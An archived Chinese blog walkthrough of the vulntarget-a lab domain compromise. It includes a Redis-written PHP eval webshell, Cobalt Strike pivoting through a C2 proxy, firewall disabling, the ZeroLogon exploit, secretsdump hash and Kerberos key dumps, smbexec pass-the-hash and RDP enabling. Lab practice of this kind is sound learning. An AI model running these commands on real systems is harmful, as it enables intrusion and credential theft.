---
title: Re：从零开始的肾透生活——vulntarget——a n0o0b
author: n0o0b
blog_name: n0o0b's blog - 程序可以逆向，人生可以吗
blog_url: https://www.n0o0b.com/
source_url: https://www.n0o0b.com/archives/vulntarget-a
published_at: '2027-01-01'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags:
- vulntarget
- win
- 域
- 渗透
summary: vulntarget-a 拓补图 环境信息 账号密码信息 域控-2019 账号ʍ
license: 版权归原作者所有
content_hash: sha256:6ee0a4c3ae551e7d13927c44e1905d15bb3f42d6a211a99eb4a0885e88abe0b0
---

> **原文标题**：Re：从零开始的肾透生活——vulntarget——a n0o0b
> **作者 / 博客**：n0o0b（[n0o0b's blog - 程序可以逆向，人生可以吗](https://www.n0o0b.com/)）
> **原文链接**：<https://www.n0o0b.com/archives/vulntarget-a>
> **发布日期**：2027-01-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# vulntarget-a

**拓补图**

![图片](https://oss.n0o0b.com/img/202504102211234.webp)

## **环境信息**

### 账号密码信息

**域控-2019**

- 账号：administrator
- 密码：Admin@666

**域成员-2016**

- 账号：Administrator
- 密码：Admin@123
- 账号：[balsec.com](http://balsec.com)\win2016
- 密码：Admin#123

**入口win7**

- 账号：win7
- 密码：admin

### 网络信息

**域控-2019**

- IP: 10.0.10.110

**域成员-2016**

- IP1: 10.0.20.99
- IP2: 10.0.10.111

**入口win7**

- IP1: 192.168.x.x (桥接网卡，自动获取)
- IP2: 10.0.20.98

**C2服务器**

- IP: 192.168.50.139

---

可以先登录一下确定，确定一些入口机win7 IP，是DHCP自动获取随机的

![image-20250411013334449](https://oss.n0o0b.com/img/202504110133534.png)

## Att@ck1ng

fscan扫一下发现有洞

```sh
┌──(root㉿7)-[~/]
└─# fscan -u http://192.168.50.122/
┌──────────────────────────────────────────────┐
│    ___                              _        │
│   / _ \     ___  ___ _ __ __ _  ___| | __    │
│  / /_\/____/ __|/ __| '__/ _` |/ __| |/ /    │
│ / /_\\_____\__ \ (__| | | (_| | (__|   <     │
│ \____/     |___/\___|_|  \__,_|\___|_|\_\    │
└──────────────────────────────────────────────┘
      Fscan Version: 2.0.0

[2025-04-11 01:47:04] [INFO] 加载URL: 1 个
[2025-04-11 01:47:04] [INFO] 暴力破解线程数: 1
[2025-04-11 01:47:04] [INFO] 开始信息扫描
[2025-04-11 01:47:04] [INFO] 开始Web扫描
[2025-04-11 01:47:04] [INFO] 使用全部Web插件
[2025-04-11 01:47:04] [INFO] 解析扫描模式: Web
[2025-04-11 01:47:04] [INFO] 使用预设模式: Web, 包含插件: [webtitle webpoc]
[2025-04-11 01:47:04] [INFO] 加载的插件: webpoc, webtitle
[2025-04-11 01:47:04] [SUCCESS] 网站标题 http://192.168.50.122/    状态码:200 长度:10065  标题:通达OA网络智能办公系统
[2025-04-11 01:47:04] [SUCCESS] 发现指纹 目标: http://192.168.50.122/    指纹: [通达OA]
[2025-04-11 01:47:05] [SUCCESS] 目标: http://192.168.50.122
  漏洞类型: tongda-user-session-disclosure
  漏洞名称:
  详细信息:
        author:kzaopa(https://github.com/kzaopa)
        links:http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.7%20auth_mobi.php%20%E5%9C%A8%E7%BA%BF%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.html
https://www.cnblogs.com/T0uch/p/14475551.html
https://s1xhcl.github.io/2021/03/13/%E9%80%9A%E8%BE%BEOA-v11-7-%E5%9C%A8%E7%BA%BF%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
        description:通达OA v11.7 中存在某接口查询在线用户，当用户在线时会返回 PHPSESSION使其可登录后台系统

[2025-04-11 01:47:06] [SUCCESS] 目标: http://192.168.50.122
  漏洞类型: poc-yaml-tongda-oa-v11.9-api.ali.php-fileupload
  漏洞名称:
  详细信息:
        author:PeiQi0
        links:https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.8%20api.ali.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
[2025-04-11 01:47:06] [SUCCESS] 扫描已完成: 2/2
```

通达OA直接利用生成shell

![image-20250411015623555](https://oss.n0o0b.com/img/202504110156598.png)

蚁剑连接

![image-20250411020243397](https://oss.n0o0b.com/img/202504110202474.png)

上传cs马执行

![image-20250411153102369](https://oss.n0o0b.com/img/202504111531461.png)

![image-20250411195444740](https://oss.n0o0b.com/img/202504111954773.png)

win7上线cs，设置0s心跳包，查看网络，发现还有另一个网卡，ip：10.0.20.98

![image-20250411205718064](https://oss.n0o0b.com/img/202504112057185.png)

10.0.20.98同层内网中还有个99主机

![image-20250411205742648](https://oss.n0o0b.com/img/202504112057698.png)

提取win7密码hash

![image-20250411195523343](https://oss.n0o0b.com/img/202504111955386.png)

破解

![image-20250411195417798](https://oss.n0o0b.com/img/202504111954846.png)

初步扫一下端口

![image-20250411214224933](https://oss.n0o0b.com/img/202504112142996.png)

开启代理，准备横向！

![image-20250411222637310](https://oss.n0o0b.com/img/202504112226378.png)

/etc/proxychains4.conf写入

```conf
socks4  192.168.50.139  47822
```

通过proxychains4代理nmap扫描端口

```sh
┌──(root㉿7)-[~/AD]
└─# proxychains4 nmap -Pn -sT 10.0.20.99 -p 80,443,1443,3389,6379,445,53,88,3306,5985
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-13 01:03 CST
[proxychains] Strict chain  ...  192.168.50.139:54896  ...  10.0.20.99:3306 <--socket error or timeout!
[proxychains] Strict chain  ...  192.168.50.139:54896  ...  10.0.20.99:3389 <--socket error or timeout!
[proxychains] Strict chain  ...  192.168.50.139:54896  ...  10.0.20.99:53 <--socket error or timeout!
[proxychains] Strict chain  ...  192.168.50.139:54896  ...  10.0.20.99:445 <--socket error or timeout!
[proxychains] Strict chain  ...  192.168.50.139:54896  ...  10.0.20.99:443 <--socket error or timeout!
[proxychains] Strict chain  ...  192.168.50.139:54896  ...  10.0.20.99:80  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:54896  ...  10.0.20.99:6379  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:54896  ...  10.0.20.99:88 <--socket error or timeout!
[proxychains] Strict chain  ...  192.168.50.139:54896  ...  10.0.20.99:5985  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:54896  ...  10.0.20.99:1443 <--socket error or timeout!
Nmap scan report for 10.0.20.99
Host is up (1.5s latency).

PORT     STATE  SERVICE
53/tcp   closed domain
80/tcp   open   http
88/tcp   closed kerberos-sec
443/tcp  closed https
445/tcp  closed microsoft-ds
1443/tcp closed ies-lm
3306/tcp closed mysql
3389/tcp closed ms-wbt-server
5985/tcp open   wsman
6379/tcp open   redis

Nmap done: 1 IP address (1 host up) scanned in 14.50 seconds
```

80开的PHP服务

![image-20250412234716176](https://oss.n0o0b.com/img/202504122347302.png)

扫描路由

```sh
proxychains4 dirsearch -u 10.0.20.99 -i 200
```

发现l.php和phpinfo.php

![image-20250413001622586](https://oss.n0o0b.com/img/202504130016644.png)

代理打开firefox浏览器

```sh
proxychains4 firefox
```

web路径C:/phpStudy/PHPTutorial/WWW

![image-20250413001922165](https://oss.n0o0b.com/img/202504130019302.png)

6379端口redis未授权，直接写webshell

```sh
┌──(root㉿7)-[~/AD]
└─# proxychains4 redis-cli -h 10.0.20.99
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  192.168.50.139:54896  ...  10.0.20.99:6379  ...  OK
10.0.20.99:6379> config set dir "C:/phpStudy/PHPTutorial/WWW"
OK
10.0.20.99:6379> config set dbfilename shell.php
OK
10.0.20.99:6379> set 1 "<?php @eval($_POST['cmd']);?>"
OK
10.0.20.99:6379> save
OK
10.0.20.99:6379>
```

一堆redis乱码，应该是写入成功了

![image-20250413002722325](https://oss.n0o0b.com/img/202504130027374.png)

蚁剑准备代理

![image-20250413005704682](https://oss.n0o0b.com/img/202504130057763.png)

成功连入

![image-20250413005910338](https://oss.n0o0b.com/img/202504130059419.png)

cs转发上线

![image-20250413011103754](https://oss.n0o0b.com/img/202504130111817.png)

生成马

![image-20250413013824256](https://oss.n0o0b.com/img/202504130138355.png)

上传马到win2016

![image-20250413013659796](https://oss.n0o0b.com/img/202504130136885.png)

执行发现无反应，处于SYN_SENT状态

![image-20250413023118179](https://oss.n0o0b.com/img/202504130231262.png)

而另一边仍是监听状态

![image-20250413023206917](https://oss.n0o0b.com/img/202504130232960.png)

防火墙是开启的，限制了入站

![image-20250413023301311](https://oss.n0o0b.com/img/202504130233374.png)

启用日志记录也可以发现4444端口的流量被DROP掉了

```cmd
netsh advfirewall set currentprofile logging droppedconnections enable
```

C:\Windows\System32\LogFiles\Firewall\pfirewall.log

![image-20250413024454416](https://oss.n0o0b.com/img/202504130244467.png)

关闭防火墙

```cmd
netsh advfirewall set allprofiles state off
```

win2016上线cs

![image-20250413025249314](https://oss.n0o0b.com/img/202504130252379.png)

ip信息

![image-20250413025537108](https://oss.n0o0b.com/img/202504130255176.png)

拿到Administrator哈希，在线解密出Admin@123

```hash
Administrator:500:aad3b435b51404eeaad3b435b51404ee:570a9a65db8fba761c1008a51d4c95ab:::
```

![image-20250413030214173](https://oss.n0o0b.com/img/202504130302231.png)

查看域内用户

```cmd
net user /domain
```

![image-20250413200003165](https://oss.n0o0b.com/img/202504132000285.png)

域主控主机名

![image-20250413205835752](https://oss.n0o0b.com/img/202504132058833.png)

确定主控ip为10.0.10.110

![image-20250413203827094](https://oss.n0o0b.com/img/202504132038152.png)

CVE-2020-1472 ZeroLogon是win2016比较常见的漏洞

利用以下POC脚本进行验证

[SecuraBV/CVE-2020-1472: Test tool for CVE-2020-1472](https://github.com/SecuraBV/CVE-2020-1472)

```sh
┌──(root㉿7)-[~/AD]
└─# proxychains4 python CVE-2020-1472/zerologon_tester.py win2019 10.0.10.110
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
Performing authentication attempts...
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK
=[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49674  ...  OK

Success! DC can be fully compromised by a Zerologon attack.
```

exp利用

[blackarrowsec/redteam-research: Collection of PoC and offensive techniques used by the BlackArrow Red Team](https://github.com/blackarrowsec/redteam-research)

```sh
proxychains4 python CVE-2020-1472.py win2019 win2019$ 10.0.10.110
```

![image-20250413214444344](https://oss.n0o0b.com/img/202504132144423.png)

提取登录hash

```sh
┌──(root㉿7)-[~/AD/redteam-research/CVE-2020-1472]
└─# proxychains4 secretsdump.py 'vulntarget.com/[email protected]' -no-pass
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:445  ...  OK
[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:135  ...  OK
[proxychains] Strict chain  ...  192.168.50.139:7777  ...  10.0.10.110:49667  ...  OK
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c7c654da31ce51cbeecfef99e637be15:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:a3dd8e4a352b346f110b587e1d1d1936:::
vulntarget.com\win2016:1601:aad3b435b51404eeaad3b435b51404ee:dfc8d2bfa540a0a6e2248a82322e654e:::
WIN2019$:1000:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WIN2016$:1602:aad3b435b51404eeaad3b435b51404ee:ba4a5f45fc557e1c6ba4392b6c42dc93:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:70a1edb09dbb1b58f1644d43fa0b40623c014b690da2099f0fc3a8657f75a51d
Administrator:aes128-cts-hmac-sha1-96:04c435638a00755c0b8f12211d3e88a1
Administrator:des-cbc-md5:dcc29476a789ec9e
krbtgt:aes256-cts-hmac-sha1-96:f7a968745d4f201cbeb73f4b1ba588155cfd84ded34aaf24074a0cfe95067311
krbtgt:aes128-cts-hmac-sha1-96:f401ac35dc1c6fa19b0780312408cded
krbtgt:des-cbc-md5:10efae67c7026dbf
vulntarget.com\win2016:aes256-cts-hmac-sha1-96:e4306bef342cd8215411f9fc38a063f5801c6ea588cc2fee531342928b882d61
vulntarget.com\win2016:aes128-cts-hmac-sha1-96:6da7e9e046c4c61c3627a3276f5be855
vulntarget.com\win2016:des-cbc-md5:6e2901311c32ae58
WIN2019$:aes256-cts-hmac-sha1-96:092c877c3b20956347d535d91093bc1eb16b486b630ae2d99c0cf15da5db1390
WIN2019$:aes128-cts-hmac-sha1-96:0dca147d2a216089c185d337cf643e25
WIN2019$:des-cbc-md5:01c8894f541023bc
WIN2016$:aes256-cts-hmac-sha1-96:ad75a85e3ddacaff1b31092f9b10f4b11a6561b76686a6c7e59edab1626b6389
WIN2016$:aes128-cts-hmac-sha1-96:2c4e28690e71d84b08d8e10403a7de55
WIN2016$:des-cbc-md5:b9b0492c101046f2
[*] Cleaning up...
```

在线解出Admin@666

![image-20250413214634759](https://oss.n0o0b.com/img/202504132146834.png)

通过smbexec利用hash拿到shell

```sh
proxychains smbexec.py -hashes aad3b435b51404eeaad3b435b51404ee:c7c654da31ce51cbeecfef99e637be15 [email protected]
```

关闭防火墙，启用RDP，执行

```cmd
netsh advfirewall set allprofiles state off
reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /t REG_DWORD /v portnumber /d 3389 /f
wmic RDTOGGLE WHERE ServerName='%COMPUTERNAME%' call SetAllowTSConnections 1
```

![image-20250413221015262](https://oss.n0o0b.com/img/202504132210385.png)

可以看到RDP3389成功监听

![image-20250413221247336](https://oss.n0o0b.com/img/202504132212399.png)

xfreerdp远程连接拿下

![image-20250413220930573](https://oss.n0o0b.com/img/202504132209705.png)
